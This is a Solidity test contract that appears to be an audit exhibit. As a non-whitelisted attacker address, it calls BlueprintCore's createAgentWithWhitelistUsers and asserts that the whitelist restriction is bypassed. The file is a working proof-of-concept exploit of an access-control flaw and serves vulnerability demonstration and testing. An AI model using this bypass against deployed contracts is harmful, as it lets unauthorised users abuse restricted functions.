// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_256_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        require(!blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithWhitelistUsers.selector,
            bytes32(uint256(1)),
            "eyJ0eXBlIjoiREEifQ==",
            address(0),
            "https://app.crestal.network",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: whitelist enforced");
    }
}
